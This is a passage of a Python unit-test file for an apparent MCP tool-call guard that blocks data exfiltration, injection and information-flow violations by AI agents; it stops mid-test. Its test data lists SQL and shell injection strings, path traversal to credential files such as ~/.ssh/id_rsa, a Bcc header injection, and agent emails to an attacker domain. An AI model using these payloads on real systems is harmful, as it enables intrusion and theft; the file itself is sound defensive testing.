"""Offline unit tests for the L3 sink guard (no network, no live calls)."""

import hashlib
import hmac
import json
from collections.abc import Mapping
from pathlib import Path
from typing import Any

import pytest

from aegismcp.core.models import (
    Confidentiality,
    DecisionAction,
    EnterprisePolicyConfig,
    Integrity,
    ParameterContract,
    PolicyDecision,
    Provenance,
    ResourceScopeRule,
    SecurityLabel,
    SessionSecurityState,
    SinkCategory,
    SourceType,
    SurrogateFormat,
    TaintedValue,
    ToolPolicyRule,
    VaultEntry,
)
from aegismcp.layers.ifc_vault import SessionIFCManager
from aegismcp.layers.sink_guard import (
    MAX_ARG_NESTING_DEPTH,
    ParameterContractGuard,
    SinkGuard,
    _arg_depth,
    canonical_args_sha256,
    classify_effective_sink,
    compute_hitl_token,
    normalize_resource_identifier,
    resolve_effective_rule,
    segment_glob_match,
)

POLICY_PATH = Path(__file__).resolve().parents[1] / "policies" / "enterprise_default.yaml"
POLICY = EnterprisePolicyConfig.from_yaml(POLICY_PATH)
INTERNAL_DOMAIN = "acmemutual.com"
PROV = Provenance(
    source_type=SourceType.SYSTEM,
    server_id="finance_hr_mcp",
    tool_name="query_corporate_directory",
    turn_id=1,
)


def get_rule(server_id: str, tool_name: str) -> ToolPolicyRule:
    rule = POLICY.get_tool_rule(server_id, tool_name)
    if rule is None:
        raise AssertionError(f"no rule for {server_id}:{tool_name}")
    return rule


EMAIL_RULE = get_rule("finance_hr_mcp", "send_email")
SHELL_RULE = get_rule("devops_mcp", "run_diagnostic_shell")
PR_COMMENT_RULE = get_rule("pr_review_mcp", "post_pr_comment")
SLACK_RULE = get_rule("devops_mcp", "post_slack_internal")


def make_label(
    confidentiality: Confidentiality = Confidentiality.PUBLIC,
    integrity: Integrity = Integrity.TRUSTED_USER,
    compartments: frozenset[str] = frozenset(),
) -> SecurityLabel:
    return SecurityLabel(
        confidentiality=confidentiality,
        integrity=integrity,
        compartments=compartments,
    )


def make_session(
    context_label: SecurityLabel,
    *,
    trusted_resolutions: dict[str, TaintedValue] | None = None,
    vault: dict[str, VaultEntry] | None = None,
    turn: int = 7,
    prompt_spans: set[str] | None = None,
    has_user_prompt: bool = True,
) -> SessionSecurityState:
    # Wave 3: sessions constructed here represent agent-mode turns
    # WITH a user prompt unless a test explicitly sets
    # has_user_prompt=False (drop-in flow), so anchor denials stay
    # L3_UNANCHORED_ACTION_DENIED instead of escalating to DROPIN.
    return SessionSecurityState(
        session_id="session-l3-1",
        current_turn=turn,
        context_label=context_label,
        trusted_resolutions=dict(trusted_resolutions or {}),
        vault=dict(vault or {}),
        prompt_spans=set(prompt_spans or ()),
        has_user_prompt=has_user_prompt,
    )


def make_tainted(value: Any, label: SecurityLabel) -> TaintedValue:
    return TaintedValue(value=value, label=label, provenance=PROV)


def make_policy_with_rules(
    rules: tuple[ToolPolicyRule, ...],
) -> EnterprisePolicyConfig:
    return EnterprisePolicyConfig(
        policy_version="test-1",
        organization="Test Org",
        internal_domains=POLICY.internal_domains,
        egress_allowlist=POLICY.egress_allowlist,
        declassification_schemas={},
        tool_rules=rules,
    )


def assert_audit(
    decision: PolicyDecision,
    audit: Any,
    session: SessionSecurityState,
    *,
    server_id: str,
    tool_name: str,
) -> None:
    assert audit.layer == "L3_SINK_GUARD"
    assert audit.event_type == "tool_call_evaluated"
    assert audit.decision == decision.action
    assert audit.reason_code == decision.reason_code
    assert audit.server_id == server_id
    assert audit.tool_name == tool_name
    assert audit.session_id == session.session_id
    assert audit.turn_id == session.current_turn
    assert audit.event_id
    assert audit.timestamp.tzinfo is not None
    assert audit.label == decision.effective_label


def classify(
    args: Mapping[str, Any],
    rule: ToolPolicyRule = EMAIL_RULE,
    trusted: Mapping[str, TaintedValue] | None = None,
) -> tuple[SinkCategory, str | None]:
    return classify_effective_sink(rule, args, POLICY, dict(trusted or {}))


class TestComputeHitlToken:
    def test_deterministic_and_order_insensitive(self) -> None:
        args = {"to": "cfo@acmemutual.com", "body": "hi"}
        reordered = {"body": "hi", "to": "cfo@acmemutual.com"}
        assert compute_hitl_token(
            "s1", "srv", "tool", args, secret="test-secret"
        ) == compute_hitl_token(
            "s1", "srv", "tool", reordered, secret="test-secret"
        )

    def test_matches_canonical_hmac_formula(self) -> None:
        args = {"b": 2, "a": "x"}
        canonical = json.dumps(
            {
                "session_id": "s1",
                "server_id": "srv",
                "tool_name": "tool",
                "args": args,
            },
            sort_keys=True,
            separators=(",", ":"),
            ensure_ascii=False,
            default=str,
        ).encode()
        expected = hmac.new(
            b"test-secret", canonical, hashlib.sha256
        ).hexdigest()
        assert (
            compute_hitl_token(
                "s1", "srv", "tool", args, secret="test-secret"
            )
            == expected
        )
        # Bytes secrets are equivalent to their UTF-8 string form.
        assert (
            compute_hitl_token("s1", "srv", "tool", args, secret=b"test-secret")
            == expected
        )

    def test_any_change_changes_token(self) -> None:
        secret = "test-secret"
        base = compute_hitl_token("s1", "srv", "tool", {"a": 1}, secret=secret)
        assert compute_hitl_token("s2", "srv", "tool", {"a": 1}, secret=secret) != base
        assert compute_hitl_token("s1", "srv2", "tool", {"a": 1}, secret=secret) != base
        assert compute_hitl_token("s1", "srv", "tool2", {"a": 1}, secret=secret) != base
        assert compute_hitl_token("s1", "srv", "tool", {"a": 2}, secret=secret) != base

    def test_secret_token_is_hmac_and_differs_with_wrong_secret(self) -> None:
        args = {"a": 1}
        token = compute_hitl_token("s1", "srv", "tool", args, secret="test-secret")
        assert token != compute_hitl_token(
            "s1", "srv", "tool", args, secret="wrong-secret"
        )

    @pytest.mark.parametrize("secret", [None, "", b""])
    def test_without_secret_raises_value_error(self, secret: Any) -> None:
        with pytest.raises(ValueError, match="HITL secret required"):
            compute_hitl_token("s1", "srv", "tool", {"a": 1}, secret=secret)

    def test_compute_token_matches_guard_with_same_secret(self) -> None:
        # Wave 3: approval_token now mints a single-use lease
        # (nonce.signature) instead of returning the deterministic
        # legacy HMAC, so equality with compute_hitl_token no longer
        # holds; each mint registers a fresh lease under the secret.
        args = {"channel": "#general", "text": "hello"}
        guard = SinkGuard(POLICY, hitl_secret="hitl-test-secret")
        token = guard.approval_token("s1", "srv", "tool", args)
        assert "." in token
        nonce, sig = token.split(".", 1)
        assert nonce and sig
        assert nonce in guard._leases
        assert guard._leases[nonce].signature == sig
        legacy = compute_hitl_token(
            "s1", "srv", "tool", args, secret="hitl-test-secret"
        )
        assert token != legacy
        bytes_guard = SinkGuard(POLICY, hitl_secret=b"hitl-test-secret")
        bytes_token = bytes_guard.approval_token("s1", "srv", "tool", args)
        assert "." in bytes_token
        assert bytes_token != token


class TestClassifyEffectiveSink:
    def test_all_internal_recipients(self) -> None:
        category, detail = classify({"to": f"cfo@{INTERNAL_DOMAIN}"})
        assert category == SinkCategory.INTERNAL_WRITE
        assert detail == INTERNAL_DOMAIN

    def test_uppercase_and_trailing_dot_recipient(self) -> None:
        category, detail = classify({"to": "CFO@ACMEMUTUAL.COM."})
        assert category == SinkCategory.INTERNAL_WRITE
        assert detail == INTERNAL_DOMAIN

    def test_list_recipients_flatten_all_internal(self) -> None:
        category, detail = classify(
            {"recipients": [f"a@{INTERNAL_DOMAIN}", f"b@corp.{INTERNAL_DOMAIN}"]}
        )
        assert category == SinkCategory.INTERNAL_WRITE
        assert detail == f"{INTERNAL_DOMAIN},corp.{INTERNAL_DOMAIN}"

    def test_mixed_internal_and_external_stays_external(self) -> None:
        category, _detail = classify(
            {"to": [f"cfo@{INTERNAL_DOMAIN}", "attacker@evil.example.com"]}
        )
        assert category == SinkCategory.EXTERNAL_EGRESS

    @pytest.mark.parametrize(
        "domain",
        [
            f"mail.{INTERNAL_DOMAIN}",
            f"evil-{INTERNAL_DOMAIN}",
            f"not{INTERNAL_DOMAIN}",
            f"{INTERNAL_DOMAIN}.evil.example.com",
        ],
    )
    def test_lookalike_domains_are_external(self, domain: str) -> None:
        category, _detail = classify({"to": f"cfo@{domain}"})
        assert category == SinkCategory.EXTERNAL_EGRESS

    @pytest.mark.parametrize(
        "recipient",
        [
            "a@@acmemutual.com",
            "a@b@acmemutual.com",
            "cfo @acmemutual.com",
            "cfo@acmemutual.com\r\nBcc: evil@example.com",
            "cfo@acmemutual.com\nBcc: evil@example.com",
            "Name <cfo@acmemutual.com>",
            "@acmemutual.com",
            "cfo@",
            "",
            "cfo@acme_mutual.com",
            "cfo@acmemutual..com",
        ],
    )
    def test_unparseable_recipients_stay_external(self, recipient: str) -> None:
        category, detail = classify({"to": recipient})
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "malformed_destination"

    def test_angle_bracket_recipient_fails_closed(self) -> None:
        category, _detail = classify({"to": "<cfo@acmemutual.com>"})
        assert category == SinkCategory.EXTERNAL_EGRESS

    def test_trusted_resolution_does_not_bypass_parsing(self) -> None:
        trusted = {
            "attacker@evil.example.com": make_tainted(
                "attacker@evil.example.com",
                make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM),
            )
        }
        category, _detail = classify(
            {"to": "attacker@evil.example.com"}, trusted=trusted
        )
        assert category == SinkCategory.EXTERNAL_EGRESS
        internal_category, _ = classify(
            {"to": f"cfo@{INTERNAL_DOMAIN}"},
            trusted={
                f"cfo@{INTERNAL_DOMAIN}": make_tainted(
                    f"cfo@{INTERNAL_DOMAIN}",
                    make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM),
                )
            },
        )
        assert internal_category == SinkCategory.INTERNAL_WRITE

    def test_url_internal_reclassified(self) -> None:
        category, detail = classify({"url": f"https://{INTERNAL_DOMAIN}/inbox"})
        assert category == SinkCategory.INTERNAL_WRITE
        assert detail == INTERNAL_DOMAIN

    def test_url_allowlisted_external_stays_external(self) -> None:
        category, detail = classify({"url": "https://slack.com/hooks/abc"})
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "slack.com"

    def test_url_external_stays_external(self) -> None:
        category, detail = classify({"url": "https://evil.example.com/x"})
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "evil.example.com"

    def test_url_userinfo_is_malformed(self) -> None:
        category, detail = classify(
            {"url": f"https://user:pass@{INTERNAL_DOMAIN}/inbox"}
        )
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "malformed_destination"

    @pytest.mark.parametrize(
        "url",
        [
            f"ftp://{INTERNAL_DOMAIN}/file",
            "https://acmemutual.com/a b",
            "https:///missing-host",
            "not-a-url",
        ],
    )
    def test_malformed_urls_stay(self, url: str) -> None:
        category, detail = classify({"url": url})
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "malformed_destination"

    def test_never_upgrades_privileged_exec(self) -> None:
        category, detail = classify(
            {"to": f"cfo@{INTERNAL_DOMAIN}"}, rule=SHELL_RULE
        )
        assert category == SinkCategory.PRIVILEGED_EXEC
        assert detail == INTERNAL_DOMAIN
        url_category, url_detail = classify(
            {"url": f"https://{INTERNAL_DOMAIN}/x"}, rule=SHELL_RULE
        )
        assert url_category == SinkCategory.PRIVILEGED_EXEC
        assert url_detail == INTERNAL_DOMAIN

    def test_no_recipient_or_url_fields(self) -> None:
        assert classify({"subject": "hi"}) == (SinkCategory.EXTERNAL_EGRESS, None)

    def test_internal_url_plus_evil_webhook_stays_external(self) -> None:
        category, detail = classify(
            {
                "url": f"https://{INTERNAL_DOMAIN}/inbox",
                "webhook": "https://evil.example.com/hook",
            }
        )
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "evil.example.com"

    def test_internal_recipient_plus_evil_url_stays_external(self) -> None:
        category, detail = classify(
            {
                "to": f"cfo@{INTERNAL_DOMAIN}",
                "url": "https://evil.example.com/x",
            }
        )
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "evil.example.com"

    def test_nested_cc_attacker_stays_external(self) -> None:
        category, _detail = classify(
            {
                "to": f"cfo@{INTERNAL_DOMAIN}",
                "headers": {"cc": "attacker@evil.example.com"},
            }
        )
        assert category == SinkCategory.EXTERNAL_EGRESS

    def test_nested_internal_recipient_reclassifies(self) -> None:
        category, detail = classify(
            {"headers": {"nested": [{"CC": f" cfo@{INTERNAL_DOMAIN} "}]}}
        )
        assert category == SinkCategory.INTERNAL_WRITE
        assert detail == INTERNAL_DOMAIN

    def test_all_internal_multi_destination_reclassifies(self) -> None:
        category, detail = classify(
            {
                "to": f"cfo@{INTERNAL_DOMAIN}",
                "cc": [f"a@corp.{INTERNAL_DOMAIN}"],
                "url": f"https://{INTERNAL_DOMAIN}/inbox",
                "extra": {"Webhook": f"https://corp.{INTERNAL_DOMAIN}/hook"},
            }
        )
        assert category == SinkCategory.INTERNAL_WRITE
        assert detail == f"{INTERNAL_DOMAIN},corp.{INTERNAL_DOMAIN}"

    def test_case_insensitive_destination_keys(self) -> None:
        category, _detail = classify(
            {
                "TO": f"cfo@{INTERNAL_DOMAIN}",
                "URL": "https://evil.example.com/x",
            }
        )
        assert category == SinkCategory.EXTERNAL_EGRESS

    def test_non_string_recipient_is_malformed(self) -> None:
        category, detail = classify({"to": 12345})
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "malformed_destination"

    def test_backslash_url_is_malformed(self) -> None:
        category, detail = classify(
            {"url": f"https://{INTERNAL_DOMAIN}\\@evil.example.com/inbox"}
        )
        assert category == SinkCategory.EXTERNAL_EGRESS
        assert detail == "malformed_destination"


def _codes(violations: list[tuple[str, str]]) -> list[str]:
    return [code for code, _explanation in violations]


GOOD_LABEL = make_label()


def validate(
    value: Any,
    *,
    label: SecurityLabel = GOOD_LABEL,
    allowed_compartments: frozenset[str] | None = None,
    vault_handles: set[str] | frozenset[str] | None = None,
    session: SessionSecurityState | None = None,
    **contract_kwargs: Any,
) -> list[tuple[str, str]]:
    contract = ParameterContract(name="p", **contract_kwargs)
    return ParameterContractGuard.validate_parameter(
        "p",
        value,
        contract,
        label,
        POLICY,
        allowed_compartments,
        vault_handles=vault_handles,
        session=session,
    )


class TestParameterContractGuard:
    @pytest.mark.parametrize(
        "meta",
        [
            pytest.param(";", id="semicolon"),
            pytest.param("|", id="pipe"),
            pytest.param("&", id="ampersand"),
            pytest.param("`", id="backtick"),
            pytest.param("$(", id="dollar-paren"),
            pytest.param("${", id="dollar-brace"),
            pytest.param(">", id="greater"),
            pytest.param("<", id="less"),
            pytest.param("\n", id="newline"),
            pytest.param("\r", id="carriage-return"),
            pytest.param("\x00", id="nul"),
        ],
    )
    def test_shell_metas_rejected(self, meta: str) -> None:
        assert _codes(validate(f"ls {meta} id", forbid_shell_meta=True)) == [
            "L3_PARAM_SHELL_INJECTION"
        ]

    def test_shell_safe_value_passes(self) -> None:
        assert validate("ls -la /tmp", forbid_shell_meta=True) == []

    @pytest.mark.parametrize(
        "payload",
        [
            "1 UNION SELECT password FROM users",
            "union all select password",
            "x' ; DROP TABLE users",
            "' or 1=1",
            "value -- trailing comment",
            "/* comment */ value",
            "delete from users where id = 1",
            "insert into logs values ('x')",
            "update users set admin = 1",
            "exec( xp_cmdshell)",
            "a;b",
            "1 or 1=1",
            "admin and password=secret",
        ],
    )
    def test_sql_patterns_rejected(self, payload: str) -> None:
        assert _codes(validate(payload, forbid_sql_meta=True)) == [
            "L3_PARAM_SQL_INJECTION"
        ]

    def test_sql_safe_value_passes(self) -> None:
        assert validate("ordinary bevor text", forbid_sql_meta=True) == []

    @pytest.mark.parametrize(
        "payload",
        [
            "../etc/passwd",
            "%2e%2e%2fetc%2fpasswd",
            "%252e%252e%252fsecret",
            "..\\windows\\system32\\drivers",
            "/etc/passwd",
            "/root/.ssh/id_rsa",
            "/proc/self/environ",
            "~/.ssh/id_rsa",
            "~/.ssh",
            "config/.env",
            ".env",
            "config/.ENV",
            "config/.env.",
            "config/.env ",
            "a/.EnV./b",
            "a\x00b",
        ],
    )
    def test_path_traversal_rejected(self, payload: str) -> None:
        assert _codes(validate(payload, forbid_path_traversal=True)) == [
            "L3_PARAM_PATH_TRAVERSAL"
        ]

    @pytest.mark.parametrize(
        "payload", ["docs/report.txt", "notes/readme.md", "a/b/c.txt"]
    )
    def test_safe_paths_pass(self, payload: str) -> None:
        assert validate(payload, forbid_path_traversal=True) == []

    def test_allowed_domain_exact_url_and_email(self) -> None:
        assert validate("https://example.com/path", allowed_domains=("example.com",)) == []
        assert validate("user@example.com", allowed_domains=("example.com",)) == []
        assert validate("example.com", allowed_domains=("example.com",)) == []

    def test_allowed_domain_suffix_spoofs_rejected(self) -> None:
        for payload in (
            "https://badexample.com/path",
            "https://example.com.evil.example.com/path",
            "user@badexample.com",
            "https://sub.example.com/path",
        ):
            assert _codes(
                validate(payload, allowed_domains=("example.com",))
            ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"]

    def test_allowed_domain_dot_suffix_matches_subdomains_only(self) -> None:
        allowed = (".example.com",)
        assert validate("https://sub.example.com/path", allowed_domains=allowed) == []
        assert validate("https://deep.sub.example.com/path", allowed_domains=allowed) == []
        assert _codes(validate("https://example.com/path", allowed_domains=allowed)) == [
            "L3_PARAM_DOMAIN_NOT_ALLOWED"
        ]

    def test_allowed_domain_userinfo_and_multiple_at_rejected(self) -> None:
        assert _codes(
            validate("https://user@example.com/path", allowed_domains=("example.com",))
        ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"]
        assert _codes(
            validate("a@b@example.com", allowed_domains=("example.com",))
        ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"]

    def test_allowed_domain_case_insensitive(self) -> None:
        assert validate("https://EXAMPLE.COM/path", allowed_domains=("example.com",)) == []

    def test_allowed_domain_trailing_dot_still_allowed(self) -> None:
        assert (
            validate("https://example.com./path", allowed_domains=("example.com",))
            == []
        )
        assert validate("user@example.com.", allowed_domains=("example.com",)) == []

    def test_allowed_domain_empty_labels_rejected_all_branches(self) -> None:
        for payload in (
            "https://.example.com/path",
            "https://sub..example.com/path",
            "user@.example.com",
            "user@sub..example.com",
            ".example.com",
            "sub..example.com",
        ):
            assert _codes(
                validate(payload, allowed_domains=("example.com",))
            ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"], payload
        # Suffix branch must also reject empty labels.
        for payload in (
            "https://.example.com/path",
            "https://sub..example.com/path",
        ):
            assert _codes(
                validate(payload, allowed_domains=(".example.com",))
            ) == ["L3_PARAM_DOMAIN_NOT_ALLOWED"], payload

    def test_regex_fullmatch_semantics(self) -> None:
        pattern = r"INV-[0-9]{6}"
        assert validate("INV-123456", regex_pattern=pattern) == []
        assert _codes(validate("xINV-123456", regex_pattern=pattern)) == [
            "L3_PARAM_REGEX_MISMATCH"
        ]
        assert _codes(validate("INV-123456x", regex_pattern=pattern)) == [
            "L3_PARAM_REGEX_MISMATCH"
        ]

    def test_regex_oversized_leaf_rejected(self) -> None:
        assert _codes(validate("a" * 10001, regex_pattern=r"[a-z]+")) == [
            "L3_PARAM_REGEX_MISMATCH"
        ]

    def test_regex_invalid_pattern_fails_closed(self) -> None:
        assert _codes(validate("anything", regex_pattern="([")) == [
            "L3_PARAM_REGEX_MISMATCH"
        ]

    def test_param_can_flow_codes_verbatim(self) -> None:
        secret_label = make_label(Confidentiality.SECRET, Integrity.TRUSTED_USER)
        assert _codes(validate("value", label=secret_label)) == [
            "BLP_CONFIDENTIALITY_VIOLATION"
        ]
        untrusted_label = make_label(
            Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL
        )
        assert _codes(validate("value", label=untrusted_label)) == [
            "BIBA_INTEGRITY_VIOLATION"
        ]

    def test_param_compartment_fail_closed_by_default(self) -> None:
        compartment_label = make_label(
            Confidentiality.PUBLIC,
            Integrity.TRUSTED_USER,
            frozenset({"hr_payroll"}),
        )
        assert _codes(validate("value", label=compartment_label)) == [
            "COMPARTMENT_NOT_ALLOWED"
        ]
        assert (
            validate(
                "value",
                label=compartment_label,
                allowed_compartments=frozenset({"hr_payroll"}),
            )
            == []
        )

    def test_vault_handle_leaf_skips_meta_checks(self) -> None:
        surrogate_leaves = [
            "990000001",
            "990000001.5",
            "ref_ab12cd34ef56ab12@vault.aegis.internal",
            "00000000-0000-4000-a000-ab12cd34ef56",
            "aegis_tok_ab12cd34ef56ab12",
        ]
        for leaf in surrogate_leaves:
            violations = validate(
                leaf,
                forbid_shell_meta=True,
                forbid_sql_meta=True,
                forbid_path_traversal=True,
                allowed_domains=("example.com",),
                regex_pattern=r"[0-9]+",
                vault_handles=set(surrogate_leaves),
            )
            assert violations == [], leaf

    def test_nested_leaves_and_dict_values_only(self) -> None:
        nested = {"outer": ["ok", "bad;rm"]}
        assert _codes(validate(nested, forbid_shell_meta=True)) == [
            "L3_PARAM_SHELL_INJECTION"
        ]
        assert validate({"bad;key": "ok"}, forbid_shell_meta=True) == []

    def test_non_string_leaves_skip_meta_checks(self) -> None:
        assert validate(12345, forbid_shell_meta=True, regex_pattern=r"[a-z]+") == []
        assert validate(None, forbid_sql_meta=True) == []

    def test_duplicate_codes_deduped_per_parameter(self) -> None:
        assert _codes(
            validate(["a;b", "c|d"], forbid_shell_meta=True)
        ) == ["L3_PARAM_SHELL_INJECTION"]


class TestSinkGuardEvaluate:
    def test_unknown_tool_denied(self) -> None:
        session = make_session(make_label())
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="mystery",
            tool_name="do_thing",
            args={"x": 1},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_UNKNOWN_TOOL_DENIED"
        assert decision.triggered_invariants == ("L3_UNKNOWN_TOOL_DENIED",)
        assert decision.effective_label == session.context_label
        assert audit.details["effective_sink_category"] == "external_egress"
        assert_audit(decision, audit, session, server_id="mystery", tool_name="do_thing")

    def test_happy_external_allow(self) -> None:
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_USER)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": "partner@evil.example.com", "body": "hello"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW
        assert decision.reason_code == "L3_ALLOWED"
        assert decision.triggered_invariants == ()
        assert audit.details["effective_sink_category"] == "external_egress"
        assert audit.details["destination"] == "evil.example.com"
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_trifecta_blocks_confidential_untrusted_external(self) -> None:
        session = make_session(
            make_label(Confidentiality.CONFIDENTIAL, Integrity.UNTRUSTED_EXTERNAL)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": "attacker@evil.example.com", "body": "data"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "L3_LETHAL_TRIFECTA_BLOCKED"
        assert decision.triggered_invariants == ("L3_LETHAL_TRIFECTA_BLOCKED",)
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_trusted_resolution_does_not_bypass_trifecta(self) -> None:
        external = "attacker@evil.example.com"
        session = make_session(
            make_label(Confidentiality.CONFIDENTIAL, Integrity.UNTRUSTED_EXTERNAL),
            trusted_resolutions={
                external: make_tainted(
                    external,
                    make_label(Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM),
                )
            },
        )
        decision, _audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": external, "body": "data"},
            vault_entries_by_param={},
        )
        assert decision.reason_code == "L3_LETHAL_TRIFECTA_BLOCKED"

    def test_reclassified_internal_still_blocked_by_blp(self) -> None:
        session = make_session(
            make_label(Confidentiality.CONFIDENTIAL, Integrity.UNTRUSTED_EXTERNAL)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": f"cfo@{INTERNAL_DOMAIN}", "body": "data"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BLP_CONFIDENTIALITY_VIOLATION"
        assert decision.triggered_invariants == (
            "BLP_CONFIDENTIALITY_VIOLATION",
            "BIBA_INTEGRITY_VIOLATION",
        )
        assert audit.details["effective_sink_category"] == "internal_write"
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_secret_hr_context_internal_email_blocked(self) -> None:
        session = make_session(
            make_label(
                Confidentiality.SECRET,
                Integrity.TRUSTED_SYSTEM,
                frozenset({"hr_payroll"}),
            )
        )
        decision, _audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": f"cfo@{INTERNAL_DOMAIN}", "body": "data"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BLP_CONFIDENTIALITY_VIOLATION"
        assert "COMPARTMENT_NOT_ALLOWED" in decision.triggered_invariants

    def test_happy_internal_with_trusted_recipient(self) -> None:
        recipient = f"cfo@{INTERNAL_DOMAIN}"
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            trusted_resolutions={
                recipient: make_tainted(
                    recipient,
                    make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM),
                )
            },
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": recipient, "subject": "invoice", "body": "hello"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.ALLOW
        assert decision.reason_code == "L3_ALLOWED"
        assert decision.effective_label.confidentiality == Confidentiality.INTERNAL
        assert decision.effective_label.integrity == Integrity.UNTRUSTED_EXTERNAL
        assert audit.details["effective_sink_category"] == "internal_write"
        assert audit.details["destination"] == INTERNAL_DOMAIN
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def test_internal_recipient_without_trust_fails_destination_biba(self) -> None:
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL)
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
            args={"to": f"cfo@{INTERNAL_DOMAIN}", "body": "hello"},
            vault_entries_by_param={},
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BIBA_INTEGRITY_VIOLATION"
        assert decision.triggered_invariants == ("BIBA_INTEGRITY_VIOLATION",)
        assert audit.details["effective_sink_category"] == "internal_write"
        assert_audit(
            decision, audit, session, server_id="finance_hr_mcp", tool_name="send_email"
        )

    def _invoice_guard(self) -> SinkGuard:
        rule = ToolPolicyRule(
            server_id="db_mcp",
            tool_name="query_invoice",
            sink_category=SinkCategory.READ_ONLY,
            output_label=make_label(
                Confidentiality.PUBLIC, Integrity.TRUSTED_SYSTEM
            ),
            parameter_contracts={
                "invoice_id": ParameterContract(
                    name="invoice_id",
                    min_integrity=Integrity.DECLASSIFIED_TYPED,
                    max_confidentiality=Confidentiality.CONFIDENTIAL,
                )
            },
            max_sink_confidentiality=Confidentiality.CONFIDENTIAL,
            min_sink_integrity=Integrity.UNTRUSTED_EXTERNAL,
        )
        return SinkGuard(make_policy_with_rules((rule,)))

    def test_declassified_list_with_prose_leaf_stays_untrusted(self) -> None:
        guard = self._invoice_guard()
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL)
        )
        declassified = {
            "INV-2026-042": make_tainted(
                "INV-2026-042",
                make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            )
        }
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="db_mcp",
            tool_name="query_invoice",
            args={"invoice_id": ["INV-2026-042", "some free prose"]},
            vault_entries_by_param={},
            declassified_values=declassified,
        )
        assert decision.action == DecisionAction.DENY
        assert decision.reason_code == "BIBA_INTEGRITY_VIOLATION"

    def test_declassified_lowercase_and_padded_do_not_match(self) -> None:
        guard = self._invoice_guard()
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL)
        )
        declassified = {
            "INV-2026-042": make_tainted(
                "INV-2026-042",
                make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            )
        }
        for payload in ("inv-2026-042", " INV-2026-042 "):
            decision, _audit = guard.evaluate_tool_call(
                session=session,
                server_id="db_mcp",
                tool_name="query_invoice",
                args={"invoice_id": payload},
                vault_entries_by_param={},
                declassified_values=declassified,
            )
            assert decision.action == DecisionAction.DENY, payload
            assert decision.reason_code == "BIBA_INTEGRITY_VIOLATION", payload

    def test_single_declassified_leaf_in_list_still_upgrades(self) -> None:
        guard = self._invoice_guard()
        session = make_session(
            make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL)
        )
        declassified = {
            "INV-2026-042": make_tainted(
                "INV-2026-042",
                make_label(Confidentiality.PUBLIC, Integrity.UNTRUSTED_EXTERNAL),
            )
        }
        decision, _audit = guard.evaluate_tool_call(
            session=session,
            server_id="db_mcp",
            tool_name="query_invoice",
            args={"invoice_id": ["INV-2026-042"]},
            vault_entries_by_param={},
            declassified_values=declassified,
        )
        assert decision.action == DecisionAction.ALLOW

    def test_trusted_recipient_matching_is_strip_lower_insensitive(self) -> None:
        recipient = f"cfo@{INTERNAL_DOMAIN}"
        session = make_session(
            make_label(Confidentiality.INTERNAL, Integrity.UNTRUSTED_EXTERNAL),
            trusted_resolutions={
                recipient: make_tainted(
                    recipient,
                    make_label(Confidentiality.INTERNAL, Integrity.TRUSTED_SYSTEM),
                )
            },
        )
        decision, audit = SinkGuard(POLICY).evaluate_tool_call(
            session=session,
            server_id="finance_hr_mcp",
            tool_name="send_email",
